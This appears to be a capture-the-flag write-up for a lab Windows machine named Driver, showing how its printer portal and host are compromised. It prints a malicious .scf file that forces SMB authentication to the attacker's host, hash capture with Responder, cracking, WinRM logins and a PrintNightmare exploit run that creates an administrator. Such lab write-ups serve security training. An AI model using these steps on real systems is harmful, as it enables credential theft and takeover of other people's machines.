# Driver

## Summary

| | |
|---|---|
| **OS** | Windows |
| **Difficulty** | Easy |
| **IP** | 10.129.95.238 |
| **Date** | 2026-12-14 |

Driver exposes a Ricoh printer-management web portal (MFP Firmware Update Center) protected by HTTP Basic auth with default credentials. The portal lets you upload a "firmware" file that the support team reviews from a Windows host, so a malicious `.scf` file forces an SMB authentication back to our machine, leaking a user's NetNTLMv2 hash. Cracking the hash gives a WinRM foothold, and the host is vulnerable to PrintNightmare, which hands over SYSTEM.

> **Attack path:** HTTP Basic default creds (`admin:admin`) → malicious `.scf` upload → SMB hash capture via Responder → crack NetNTLMv2 (`tony`) → WinRM foothold → PrintNightmare (CVE-2021-1675) → `Administrator`

![Driver machine card](images/machine.jpg)

> The machine was reset mid-engagement, so some output shows a second IP (`10.129.114.184`).

## Enumeration

```bash
nmap -sS --open -Pn -p- -T5 10.129.95.238
nmap -sVC -p 80,135,445,5985 10.129.95.238
```

![Full TCP port scan](images/nmap1.jpg)

![Service and script scan](images/nmap2.jpg)

| Port | Service | Notes |
|------|---------|-------|
| 80 | HTTP | Microsoft IIS 10.0 |
| 135 | MSRPC | |
| 445 | SMB | |
| 5985 | WinRM | remote PowerShell |

The web server answers with `401 Unauthorized`. The `WWW-Authenticate` header is the key: `Basic realm="MFP Firmware Update Center. Please enter password for admin"`. It reveals both the application (a Multi-Function Printer management portal) and a valid username, `admin`.

```bash
curl -I http://10.129.95.238
```

![HTTP headers revealing the admin user and MFP portal](images/curl-headers.jpg)

For an appliance like this, default credentials are the obvious first try.

![Looking up default credentials for the portal](images/default_creds.jpg)

`admin:admin` works and we land on the Ricoh printer-management home page.

![Authenticated printer portal](images/access.jpg)

## Exploitation / Foothold

Browsing the portal, the **Firmware Update** page (`/fw_up.php`) offers a file upload. The page states the submissions are reviewed manually by the support team, which means a human on a Windows host will open whatever we upload. That rules out dropping a webshell, but it is perfect for a forced SMB authentication.

![Firmware upload form](images/web2.jpg)

A Windows `.scf` (Shell Command File) can point its `IconFile` at a UNC path. When Explorer renders the folder containing the file, it tries to fetch that icon over SMB and authenticates to us automatically. We start Responder to capture the exchange:

```bash
responder -I tun0
```

![Responder listening](images/responder1.jpg)

Then upload a `.scf` file pointing at our host:

```ini
[Shell]
Command=2
IconFile=\\10.10.15.251\tools\nothing.ico
```

As soon as the team reviews the upload, Responder captures a NetNTLMv2 hash for the user `tony`:

![NetNTLMv2 hash captured for tony](images/responder2.jpg)

We crack it offline with hashcat and rockyou:

```bash
hashcat -m 5600 hash_tony.txt /usr/share/wordlists/rockyou.txt
```

![Cracked credentials tony:liltony](images/hashcat.jpg)

This gives `tony:liltony`. With WinRM (5985) open, those credentials are enough for an interactive shell:

```bash
evil-winrm -i 10.129.95.238 -u tony -p liltony
```

![WinRM shell as tony](images/evil-winrm.jpg)

The user flag is on tony's desktop:

```powershell
type C:\Users\tony\Desktop\user.txt
```

![User flag](images/userevidence.jpg)

## Privilege Escalation

Looking around tony's profile, the PowerShell history points straight at the escalation vector:

```powershell
type C:\Users\tony\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

![PowerShell history showing Add-Printer / Ricoh driver](images/command-history.jpg)

The host installs printers using a **Ricoh PCL6** driver. A box whose whole theme is printers and printer drivers, with the Print Spooler running, is a strong hint toward **PrintNightmare (CVE-2021-1675)**. `Get-Service -Name Spooler` confirms the Spooler is running, so we upload the public PowerShell PoC:

```powershell
upload /htb/labs/driver/CVE-2021-1675.ps1
```

![Uploading the PrintNightmare PoC](images/privesc1.jpg)

Script execution is disabled by default, so we bypass the policy for the current process and run the exploit:

```powershell
Set-ExecutionPolicy Bypass -Scope Process -Force
Import-Module .\CVE-2021-1675.ps1
Invoke-Nightmare
```

![Invoke-Nightmare creating a local admin](images/privesc2.jpg)

The exploit abuses the Spooler to create a new local administrator, `adm1n:P@ssw0rd`. We reconnect over WinRM as that account:

```bash
evil-winrm -i 10.129.114.184 -u adm1n -p P@ssw0rd
```

![WinRM shell as the new local administrator](images/privesc3.jpg)

With full administrative rights, the root flag is readable on the Administrator desktop:

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

![Root flag](images/adminevidence.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `C:\Users\tony\Desktop\user.txt` |
| Root | `C:\Users\Administrator\Desktop\root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- An HTTP `WWW-Authenticate` header can leak both the product and a valid username before you ever log in. Always read the headers.
- Default credentials remain one of the most reliable footholds on appliances and management portals.
- A manual "we will review your upload" workflow is an invitation for a client-side attack. A `.scf` file forcing SMB authentication turns that review into a credential leak.
- PowerShell `ConsoleHost_history.txt` often records exactly which services and drivers matter, pointing straight at the escalation path.
- Driver is a textbook PrintNightmare target: printers, the Print Spooler, and a user with no local admin rights.
